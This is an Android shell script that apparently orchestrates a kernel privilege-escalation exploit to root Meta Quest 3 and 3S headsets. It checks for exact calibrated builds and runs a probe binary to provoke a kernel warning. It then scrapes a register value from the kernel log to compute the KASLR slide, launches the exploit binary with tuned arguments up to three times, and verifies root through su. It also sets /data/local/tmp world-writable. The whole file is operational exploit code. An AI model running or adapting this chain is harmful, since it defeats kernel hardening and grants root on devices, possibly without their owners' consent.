#!/system/bin/sh
set -u

PROFILE="${1:-}"
T=/data/local/tmp
cd "$T" || { echo "EUREKA_ERROR=cannot cd /data/local/tmp"; exit 1; }

DEV=$(getprop ro.product.device 2>/dev/null)
BUILD=$(getprop ro.build.version.incremental 2>/dev/null)
KERNEL=$(uname -r 2>/dev/null)
BOOT=$(cat /proc/sys/kernel/random/boot_id 2>/dev/null)

echo "EUREKA_DEVICE=$DEV"
echo "EUREKA_BUILD=$BUILD"
echo "EUREKA_KERNEL=$KERNEL"
echo "EUREKA_BOOT=$BOOT"

case "$PROFILE" in
  quest3)
    exp_dev=eureka; exp_build=53145330044500520
    ctype=ffffffc009ee1d38
    exargs="1600 600 100 30000 200 20000 5000 100000 200 1 auto auto 1 1 8 1 5"
    append_slide=0
    ;;
  quest3s)
    exp_dev=panther; exp_build=4183210031400610
    ctype=ffffffc009edf178
    exargs="16000 600 100 30000 200 20000 5000 100000 200 1 auto auto 1 1 64 1 5"
    append_slide=1
    ;;
  *)
    echo "EUREKA_ERROR=unknown profile '$PROFILE'"; exit 2
    ;;
esac

[ "$DEV" = "$exp_dev" ] || { echo "EUREKA_ERROR=device '$DEV' does not match profile '$PROFILE' ($exp_dev)"; exit 3; }
[ "$BUILD" = "$exp_build" ] || { echo "EUREKA_ERROR=build '$BUILD' is not calibrated for $PROFILE ($exp_build)"; exit 3; }
[ "$KERNEL" = "5.10.252-ge3ce31dc3774" ] || { echo "EUREKA_ERROR=kernel '$KERNEL' is not calibrated (need 5.10.252-ge3ce31dc3774)"; exit 3; }

wake_display() {
  input keyevent 224 >/dev/null 2>&1
}
trap 'wake_display' EXIT HUP INT TERM

SUID=$(timeout 8 su -c 'id -u' 2>/dev/null | head -n 1)
AUID=$(timeout 8 au -c 'id -u' 2>/dev/null | head -n 1)
if [ "$SUID" = "0" ] || [ "$AUID" = "0" ]; then
  echo "EUREKA_ALREADY_ROOT=1"
  echo "EUREKA_SU_UID=$SUID"
  echo "EUREKA_AU_UID=$AUID"
  echo "EUREKA_ROOT_OK=1"
  exit 0
fi

REC=$T/.hx_cranberry_boot_record
if [ -f "$REC" ]; then
  rline=$(head -n 1 "$REC" 2>/dev/null)
  case "$rline" in
    "HX_CRANBERRY_BOOT_RECORD v1 boot="*)
      rb=${rline#HX_CRANBERRY_BOOT_RECORD v1 boot=}
      if [ "$rb" = "$BOOT" ]; then
        echo "EUREKA_ERROR=An exploit attempt is already recorded for this boot ($BOOT). Reboot the headset before retrying."
        exit 4
      fi
      echo "EUREKA_INFO=ignoring old boot record from $rb"
      ;;
    *)
      echo "EUREKA_ERROR=Cranberry boot record at $REC is corrupt or unrecognized. Reboot the headset or remove that file."
      exit 4
      ;;
  esac
fi

chmod 755 wq7x_run wq7x_kprobe cranberry_payload.sh session.sh singularity_magisk.sh guard.sh asuid submount fixdir rb_daemon rb_su 2>/dev/null
chmod 644 librootbeer_su.so HorizonX-Magisk.apk 2>/dev/null
chmod 0777 "$T" 2>/dev/null
rm -f cranberry_exploit.log cranberry_kaslr.log test_payload_result session.log rootbeer_payload_result rootbeer_result rootbeer_daemon.log rootbeer_guard.log 2>/dev/null
: > session.log 2>/dev/null
: > rootbeer_payload_result 2>/dev/null
: > rootbeer_result 2>/dev/null
: > rootbeer_daemon.log 2>/dev/null
: > rootbeer_guard.log 2>/dev/null
chmod 0666 session.log rootbeer_payload_result rootbeer_result rootbeer_daemon.log rootbeer_guard.log 2>/dev/null

RMARK="HX_CRANBERRY_BOOT_RECORD v1 boot=$BOOT"
printf '%s\n' "$RMARK" > "$REC.tmp" 2>/dev/null || { echo "EUREKA_ERROR=could not write boot record"; exit 5; }
chmod 644 "$REC.tmp" 2>/dev/null
mv -f "$REC.tmp" "$REC" 2>/dev/null || { echo "EUREKA_ERROR=could not install boot record"; exit 5; }
echo "EUREKA_BOOT_RECORD=written"

sleep_display() {
  input keyevent 223 >/dev/null 2>&1
  i=0
  state=unknown
  while [ "$i" -lt 10 ]; do
    state=$(dumpsys power 2>/dev/null | grep 'mWakefulness=' | head -n 1)
    case "$state" in
      *Asleep*) echo "EUREKA_SLEEP=Asleep"; return 0 ;;
    esac
    if [ "$i" -eq 2 ]; then input keyevent 223 >/dev/null 2>&1; fi
    sleep 0.4
    i=$((i + 1))
  done
  echo "EUREKA_SLEEP=Unknown ($state)"
  return 1
}

echo "EUREKA_STAGE=probe"
sleep_display
START=$(date '+%m-%d %H:%M:%S')
echo "EUREKA_PROBE_START=$START"
timeout -k 2 30 ./wq7x_kprobe > cranberry_kaslr.log 2>&1
PRC=$?
echo "EUREKA_FILTERPROBE_RC=$PRC"
if [ "$PRC" -ne 0 ]; then
  echo "EUREKA_ERROR=filter probe failed (rc=$PRC). Reboot the headset before retrying."
  exit 6
fi

logcat -b kernel -d -t 512 > /data/local/tmp/eureka_kmsg.txt 2>/dev/null
PARSED=$(awk '
/WARNING: CPU:/ {
  inblk=1
  haspred=(index($0,"process_preds+0x6c8")>0)
  hascomm=(index($0,"Comm: wq7x_kprobe")>0)
  x=""
  stamp=substr($0,1,14)
  next
}
inblk {
  if (index($0,"end trace")>0) {
    if (haspred && hascomm && x != "") { last=x; laststamp=stamp; blocks++ }
    inblk=0
    next
  }
  if (index($0,"Comm: wq7x_kprobe")>0) hascomm=1
  if (match($0, /x28:[ ]*[0-9a-fA-F]+/)) {
    s=substr($0,RSTART,RLENGTH)
    sub(/x28:[ ]*/,"",s)
    x=s
  }
}
END {
  if (last != "") print last " " laststamp
}
' /data/local/tmp/eureka_kmsg.txt)
X28=${PARSED%% *}
STAMP=${PARSED#* }
if [ -z "$PARSED" ] || [ -z "$X28" ] || [ "$X28" = "$PARSED" ]; then
  echo "EUREKA_ERROR=No matching process_preds+0x6c8 WARN from wq7x_kprobe found in kernel log. Reboot and retry."
  exit 6
fi
echo "EUREKA_WARN_X28=$X28"
echo "EUREKA_WARN_STAMP=$STAMP"
if [ "$STAMP" \< "$START" ]; then
  echo "EUREKA_ERROR=kernel WARN ($STAMP) predates this probe ($START). Reboot and retry."
  exit 6
fi

SLIDEHEX=$(awk -v a="$X28" -v b="$ctype" '
function h2d(h,   i,c,v){
  v=0
  for(i=1;i<=length(h);i++){
    c=index("0123456789abcdef",tolower(substr(h,i,1)))-1
    v=v*16+c
  }
  return v
}
BEGIN{
  if(length(a)!=16 || length(b)!=16){ print "ERR"; exit }
  ah=h2d(substr(a,1,8)); al=h2d(substr(a,9,8))
  bh=h2d(substr(b,1,8)); bl=h2d(substr(b,9,8))
  lo=al-bl; borrow=0
  if(lo<0){ lo+=4294967296; borrow=1 }
  hi=ah-bh-borrow
  if(hi<0){ print "ERR"; exit }
  printf "%x%08x\n", hi, lo
}')
echo "EUREKA_SLIDE=$SLIDEHEX"
if [ "$SLIDEHEX" = "ERR" ] || [ -z "$SLIDEHEX" ]; then
  echo "EUREKA_ERROR=Could not compute KASLR slide. Reboot and retry."
  exit 6
fi
SLIDE_OK=$(awk -v s="$SLIDEHEX" '
function h2d(h,   i,c,v){
  v=0
  for(i=1;i<=length(h);i++){
    c=index("0123456789abcdef",tolower(substr(h,i,1)))-1
    v=v*16+c
  }
  return v
}
BEGIN{
  v=h2d(s)
  if(v<=0 || v>69269232549888){ print "0"; exit }
  if(v%2097152!=0){ print "0"; exit }
  print "1"
}')
if [ "$SLIDE_OK" != "1" ]; then
  echo "EUREKA_ERROR=KASLR slide out of range or not 2 MiB aligned. Reboot and retry."
  exit 6
fi
echo "EUREKA_SLIDE=$SLIDEHEX"

ATTEMPT=1
PAYLOAD_OK=0
while [ "$ATTEMPT" -le 3 ]; do
  echo "EUREKA_STAGE=exploit"
  echo "EUREKA_EXPLOIT_ATTEMPT=$ATTEMPT"
  sleep_display
  rm -f cranberry_exploit.log 2>/dev/null
  if [ "$append_slide" = "1" ]; then
    RUNARGS="$exargs $SLIDEHEX"
  else
    RUNARGS="$exargs"
  fi
  setsid sh -c "./wq7x_run $RUNARGS >cranberry_exploit.log 2>&1; echo EXPLOIT_RC=\$? >>cranberry_exploit.log" >/dev/null 2>&1 </dev/null &
  sleep 2
  timeout 900 sh -c 'while ! grep -q CRANBERRY_PAYLOAD_DONE cranberry_exploit.log 2>/dev/null && ! grep -q EXPLOIT_RC cranberry_exploit.log 2>/dev/null; do sleep 0.2; done'
  cat cranberry_exploit.log 2>/dev/null

  LOG=$(cat cranberry_exploit.log 2>/dev/null)
  if echo "$LOG" | grep -q 'CRANBERRY_PAYLOAD_DONE'; then
    PRC2=$(echo "$LOG" | sed -n 's/.*CRANBERRY_PAYLOAD_DONE rc=\([0-9][0-9]*\).*/\1/p' | tail -n 1)
    echo "EUREKA_PAYLOAD_RC=$PRC2"
    if [ "$PRC2" = "0" ]; then
      PAYLOAD_OK=1
      break
    fi
    echo "EUREKA_ERROR=Payload returned rc=$PRC2"
    exit 7
  fi

  CLEAN=1
  echo "$LOG" | grep -q "BOOT_ID actual=$BOOT" || CLEAN=0
  echo "$LOG" | grep -q '^EXPLOIT_RC=0' || CLEAN=0
  echo "$LOG" | grep -q 'RECLAIM done.*enforce_after=1' || CLEAN=0
  if echo "$LOG" | grep -Eq 'STAGE1_HIT|STAGE1_LEAK|STAGE2_|CRANBERRY_PAYLOAD|BRIDGE_|SESSION_RC=|ROOT_RESULT'; then CLEAN=0; fi
  NB=$(cat /proc/sys/kernel/random/boot_id 2>/dev/null)
  [ "$NB" = "$BOOT" ] || CLEAN=0
  if [ "$CLEAN" = "1" ]; then
    echo "EUREKA_CLEAN_MISS=$ATTEMPT"
    ATTEMPT=$((ATTEMPT + 1))
    sleep 1.5
    continue
  fi
  echo "EUREKA_ERROR=Exploit attempt $ATTEMPT failed and is not a clean stage-1 miss. Reboot the headset before retrying."
  exit 8
done

if [ "$PAYLOAD_OK" != "1" ]; then
  echo "EUREKA_ERROR=Exploit did not complete after 3 attempts. Reboot the headset before retrying."
  exit 8
fi

echo "EUREKA_STAGE=verify"
sleep 1
SUID=$(timeout 8 su -c 'id -u' 2>/dev/null | head -n 1)
AUID=$(timeout 8 au -c 'id -u' 2>/dev/null | head -n 1)
ENF=$(getenforce 2>/dev/null)
echo "EUREKA_SU_UID=$SUID"
echo "EUREKA_AU_UID=$AUID"
echo "EUREKA_SELINUX=$ENF"
if [ "$SUID" = "0" ] || [ "$AUID" = "0" ]; then
  echo "EUREKA_ROOT_OK=1"
  exit 0
fi
echo "EUREKA_ERROR=Exploit finished but root was not verified (su='$SUID' au='$AUID')."
exit 9
